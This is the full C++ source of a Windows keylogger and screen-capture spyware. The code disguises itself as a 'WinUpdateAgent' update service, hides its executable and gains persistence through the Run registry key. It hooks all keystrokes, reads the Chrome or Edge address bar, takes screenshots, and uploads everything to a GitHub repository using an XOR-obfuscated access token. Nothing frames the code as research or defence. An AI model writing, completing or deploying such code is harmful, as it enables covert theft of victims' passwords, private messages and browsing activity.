#include <windows.h>
#include <winhttp.h>
#include <string>
#include <vector>
#include <iostream>
#include <fstream>
#include <ctime>
#include <iomanip>
#include <gdiplus.h>
#include <uiautomation.h>
#include <psapi.h>
#include <shlobj.h>
#include <shlwapi.h>


#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "shell32.lib")


using namespace Gdiplus;

// --- CONFIGURATION ---
const std::string GITHUB_OWNER = "pant3ra"; // User should change this
const std::string GITHUB_REPO = "monitor_results";    // User should change this
const std::string GITHUB_BRANCH = "main";


const unsigned char XOR_KEY = 0x5A;
const std::vector<unsigned char> OBFUSCATED_TOKEN = {
    0x3d, 0x32, 0x2a, 0x5, 0x3b, 0x63, 0x3b, 0x15, 0x12, 0x35, 0x0, 0x17, 0x31, 0x13, 0x9, 0x2, 0x3f, 0x38, 0x3e, 0x1b, 0x6e, 0x31, 0x3d, 0x1f, 0x1c, 0x30, 0x3d, 0x31, 0x29, 0xb, 0xf, 0xa, 0x37, 0x29, 0x6b, 0x6b, 0x19, 0x6a, 0x38, 0x2a
};

// --- DATA STRUCTURES ---
struct LogEntry {
    std::string timestamp;
    std::string keystrokes;
    std::string url;
};

// --- UTILS ---
std::string GetDecodedToken() {
    std::string decoded = "";
    for (unsigned char c : OBFUSCATED_TOKEN) {
        decoded += (char)(c ^ XOR_KEY);
    }
    return decoded;
}

std::string Base64Encode(const std::vector<unsigned char>& data) {
    static const char* lut = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t len = data.size();
    std::string out;
    int val = 0, valb = -6;
    for (unsigned char c : data) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            out.push_back(lut[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) out.push_back(lut[((val << 8) >> (valb + 8)) & 0x3F]);
    while (out.size() % 4) out.push_back('=');
    return out;
}

std::string Base64Decode(const std::string& data) {
    if (data.empty()) return "";
    static const int d_lut[] = {
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-1,-1,-1,-1,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,-1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1
    };
    std::string out;
    int val = 0, valb = -8;
    for (char c : data) {
        if (c == '=') break;
        if (d_lut[(unsigned char)c] == -1) continue;
        val = (val << 6) + d_lut[(unsigned char)c];
        valb += 6;
        if (valb >= 0) {
            out.push_back((char)((val >> valb) & 0xFF));
            valb -= 8;
        }
    }
    return out;
}

std::string GetTimestampUTC(bool dateOnly) {
    time_t now = time(NULL);
    struct tm* t = gmtime(&now);
    char buf[64];
    if (dateOnly) {
        strftime(buf, sizeof(buf), "%Y-%m-%d", t);
        return "keys_" + std::string(buf) + " (UTC)";
    } else {
        strftime(buf, sizeof(buf), "%Y-%m-%d_%H-%M-%S", t);
        return "screenshot_" + std::string(buf) + " (UTC)";
    }
}

// --- PERSISTENCE ---
std::string GetInstalledPath() {
    char appDataPath[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appDataPath) == S_OK) {
        std::string targetDir = std::string(appDataPath) + "\\WinUpdateAgent";
        CreateDirectoryA(targetDir.c_str(), NULL);
        return targetDir + "\\winupdate.exe";
    }
    return "";
}

void SetAutoStart(const std::string& exePath) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "WinUpdateAgent", 0, REG_SZ, (BYTE*)exePath.c_str(), exePath.length() + 1);
        RegCloseKey(hKey);
    }
}

// --- GITHUB UPLOAD ---
bool UploadToGitHub(const std::string& filename, const std::string& content, bool isBase64, bool append) {
    HINTERNET hSession = WinHttpOpen(L"MonitorAgent/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    HINTERNET hConnect = WinHttpConnect(hSession, L"api.github.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }

    std::wstring path = L"/repos/" + std::wstring(GITHUB_OWNER.begin(), GITHUB_OWNER.end()) + L"/" + std::wstring(GITHUB_REPO.begin(), GITHUB_REPO.end()) + L"/contents/results/" + std::wstring(filename.begin(), filename.end());
    std::string token = GetDecodedToken();
    std::wstring authHeader = L"Authorization: token " + std::wstring(token.begin(), token.end());
    std::string sha = "";
    std::string existingContent = "";

    if (append) {
        HINTERNET hGetRequest = WinHttpOpenRequest(hConnect, L"GET", path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
        WinHttpAddRequestHeaders(hGetRequest, authHeader.c_str(), (ULONG)-1L, WINHTTP_ADDREQ_FLAG_ADD);
        if (WinHttpSendRequest(hGetRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0) && WinHttpReceiveResponse(hGetRequest, NULL)) {
            char buffer[4096];
            DWORD downloaded = 0;
            std::string response = "";
            while (WinHttpReadData(hGetRequest, buffer, sizeof(buffer), &downloaded) && downloaded > 0) {
                response.append(buffer, downloaded);
            }
            size_t shaPos = response.find("\"sha\":\"");
            if (shaPos != std::string::npos) {
                sha = response.substr(shaPos + 7, 40);
            }
            size_t contentPos = response.find("\"content\":\"");
            if (contentPos != std::string::npos) {
                size_t endPos = response.find("\"", contentPos + 11);
                std::string encoded = response.substr(contentPos + 11, endPos - (contentPos + 11));
                // Clean encoded string from newlines
                std::string cleanEncoded = "";
                for (char c : encoded) if (c != '\\' && c != 'n') cleanEncoded += c;
                existingContent = Base64Decode(cleanEncoded);
            }
        }
        WinHttpCloseHandle(hGetRequest);
    }

    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"PUT", path.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    WinHttpAddRequestHeaders(hRequest, authHeader.c_str(), (ULONG)-1L, WINHTTP_ADDREQ_FLAG_ADD);

    std::string newContent = existingContent + (isBase64 ? Base64Decode(content) : content);
    std::string b64Content = Base64Encode(std::vector<unsigned char>(newContent.begin(), newContent.end()));
    
    std::string body = "{\"message\":\"Upload log\",\"content\":\"" + b64Content + "\",\"branch\":\"" + GITHUB_BRANCH + "\"";
    if (!sha.empty()) body += ",\"sha\":\"" + sha + "\"";
    body += "}";

    bool result = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)body.c_str(), body.length(), body.length(), 0);
    if (result) result = WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return result;
}

// --- SCREENSHOT ---
int GetEncoderClsid(const WCHAR* format, CLSID* pClsid) {
    UINT num = 0; UINT size = 0;
    GetImageEncodersSize(&num, &size);
    if (size == 0) return -1;
    ImageCodecInfo* pImageCodecInfo = (ImageCodecInfo*)(malloc(size));
    if (pImageCodecInfo == NULL) return -1;
    GetImageEncoders(num, size, pImageCodecInfo);
    for (UINT j = 0; j < num; ++j) {
        if (wcscmp(pImageCodecInfo[j].MimeType, format) == 0) {
            *pClsid = pImageCodecInfo[j].Clsid;
            free(pImageCodecInfo);
            return j;
        }
    }
    free(pImageCodecInfo);
    return -1;
}

std::string CaptureScreenToBase64() {
    ULONG_PTR gdiplusToken;
    GdiplusStartupInput gdiplusStartupInput;
    GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    HWND hDesktop = GetDesktopWindow();
    HDC hScreen = GetDC(hDesktop);
    HDC hDC = CreateCompatibleDC(hScreen);
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HBITMAP hBitmap = CreateCompatibleBitmap(hScreen, w, h);
    SelectObject(hDC, hBitmap);
    BitBlt(hDC, 0, 0, w, h, hScreen, 0, 0, SRCCOPY);

    Bitmap* bitmap = new Bitmap(hBitmap, NULL);
    CLSID clsid;
    GetEncoderClsid(L"image/jpeg", &clsid);

    IStream* pStream = NULL;
    CreateStreamOnHGlobal(NULL, TRUE, &pStream);
    bitmap->Save(pStream, &clsid, NULL);

    STATSTG statstg;
    pStream->Stat(&statstg, STATFLAG_NONAME);
    SIZE_T size = (SIZE_T)statstg.cbSize.LowPart;
    std::vector<unsigned char> buffer(size);
    HGLOBAL hGlobal;
    GetHGlobalFromStream(pStream, &hGlobal);
    void* pData = GlobalLock(hGlobal);
    memcpy(buffer.data(), pData, size);
    GlobalUnlock(hGlobal);

    std::string b64 = Base64Encode(buffer);

    pStream->Release();
    delete bitmap;
    DeleteObject(hBitmap);
    DeleteDC(hDC);
    ReleaseDC(hDesktop, hScreen);
    GdiplusShutdown(gdiplusToken);

    return b64;
}

// --- KEY LOGGING ---
std::string keystrokeBuffer = "";
void AddToBuffer(const std::string& s) {
    keystrokeBuffer += s;
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && wParam == WM_KEYDOWN) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;
        DWORD vkCode = pKey->vkCode;
        
        char keyChar = MapVirtualKeyA(vkCode, MAPVK_VK_TO_CHAR);
        if (keyChar != 0) {
            std::string s = "";
            s += keyChar;
            AddToBuffer(s);
        } else {
            // Handle special keys like ENTER, BACKSPACE, etc.
            if (vkCode == VK_RETURN) AddToBuffer("[ENTER]");
            else if (vkCode == VK_BACK) AddToBuffer("[BS]");
            else if (vkCode == VK_SPACE) AddToBuffer(" ");
        }
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

// --- URL EXTRACTION ---
std::string GetBrowserURL(HWND hwnd) {
    HRESULT hr = CoInitialize(NULL);
    if (FAILED(hr)) return "";

    IUIAutomation* pAutomation = NULL;
    hr = CoCreateInstance(CLSID_CUIAutomation, NULL, CLSCTX_INPROC_SERVER, IID_IUIAutomation, (void**)&pAutomation);
    if (FAILED(hr)) { CoUninitialize(); return ""; }

    IUIAutomationElement* pElement = NULL;
    hr = pAutomation->ElementFromHandle(hwnd, &pElement);
    if (SUCCEEDED(hr)) {
        // Find the address bar. This is browser-specific but usually has a specific control type.
        // For Chrome/Edge, it's often an Edit control or a Custom control with specific name.
        IUIAutomationCondition* pCondition = NULL;
        VARIANT var;
        var.vt = VT_I4;
        var.lVal = UIA_EditControlTypeId;
        pAutomation->CreatePropertyCondition(UIA_ControlTypePropertyId, var, &pCondition);

        IUIAutomationElement* pAddressBar = NULL;
        pElement->FindFirst(TreeScope_Descendants, pCondition, &pAddressBar);
        if (pAddressBar) {
            VARIANT varValue;
            hr = pAddressBar->GetCurrentPropertyValue(UIA_ValueValuePropertyId, &varValue);
            if (SUCCEEDED(hr) && varValue.vt == VT_BSTR) {
                std::wstring ws(varValue.bstrVal, SysStringLen(varValue.bstrVal));
                std::string url(ws.begin(), ws.end());
                VariantClear(&varValue);
                pAddressBar->Release();
                pElement->Release();
                pCondition->Release();
                pAutomation->Release();
                CoUninitialize();
                return url;
            }
            if (varValue.vt == VT_BSTR) VariantClear(&varValue);
            pAddressBar->Release();
        }
        pCondition->Release();
    }
    if (pElement) pElement->Release();
    pAutomation->Release();
    CoUninitialize();
    return "";
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    char currentPath[MAX_PATH];
    GetModuleFileNameA(NULL, currentPath, MAX_PATH);
    std::string installedPath = GetInstalledPath();

    if (!installedPath.empty() && _stricmp(currentPath, installedPath.c_str()) != 0) {
        // Not running from installed location, perform installation
        CopyFileA(currentPath, installedPath.c_str(), FALSE);
        SetFileAttributesA(installedPath.c_str(), FILE_ATTRIBUTE_HIDDEN);
        SetAutoStart(installedPath);
        
        // Launch the installed version
        ShellExecuteA(NULL, "open", installedPath.c_str(), NULL, NULL, SW_HIDE);
        return 0; // Exit this initial process
    }

    // If we reach here, we are running from the installed location
    SetAutoStart(currentPath); // Just in case Registry key was deleted
    
    POINT lastPos;
    GetCursorPos(&lastPos);
    bool triggered = false;
    HHOOK hhkLowLevelKybd = NULL;

    while (true) {
        POINT currentPos;
        GetCursorPos(&currentPos);
        if (!triggered && (currentPos.x != lastPos.x || currentPos.y != lastPos.y)) {
            triggered = true;
            hhkLowLevelKybd = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardProc, hInstance, 0);
        }
        lastPos = currentPos;

        if (triggered) {
            char processName[MAX_PATH];
            HWND hwnd = GetForegroundWindow();
            DWORD pid;
            GetWindowThreadProcessId(hwnd, &pid);
            HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
            if (hProcess) {
                GetModuleBaseNameA(hProcess, NULL, processName, MAX_PATH);
                std::string pName = processName;
                if (pName == "chrome.exe" || pName == "msedge.exe") {
                    std::string url = GetBrowserURL(hwnd);
                    
                    // Screenshot
                    std::string b64 = CaptureScreenToBase64();
                    std::string scrFilename = GetTimestampUTC(false) + ".jpg";
                    UploadToGitHub(scrFilename, b64, true, false);

                    // Keystrokes
                    if (!keystrokeBuffer.empty()) {
                        std::string timestamp = std::to_string(time(NULL));
                        std::string logContent = "[" + timestamp + "] URL: " + url + "\n" + keystrokeBuffer + "\n";
                        std::string logFilename = GetTimestampUTC(true) + ".txt";
                        UploadToGitHub(logFilename, logContent, false, true);
                        keystrokeBuffer = ""; // Reset buffer after upload
                    }
                }
                CloseHandle(hProcess);
            }
        }

        // Pump messages for the hook
        MSG msg;
        while (PeekMessage(&msg, NULL, 0, 0, PM_REMOVE)) {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }

        Sleep(5000);
    }

    if (hhkLowLevelKybd) UnhookWindowsHookEx(hhkLowLevelKybd);
    return 0;
}
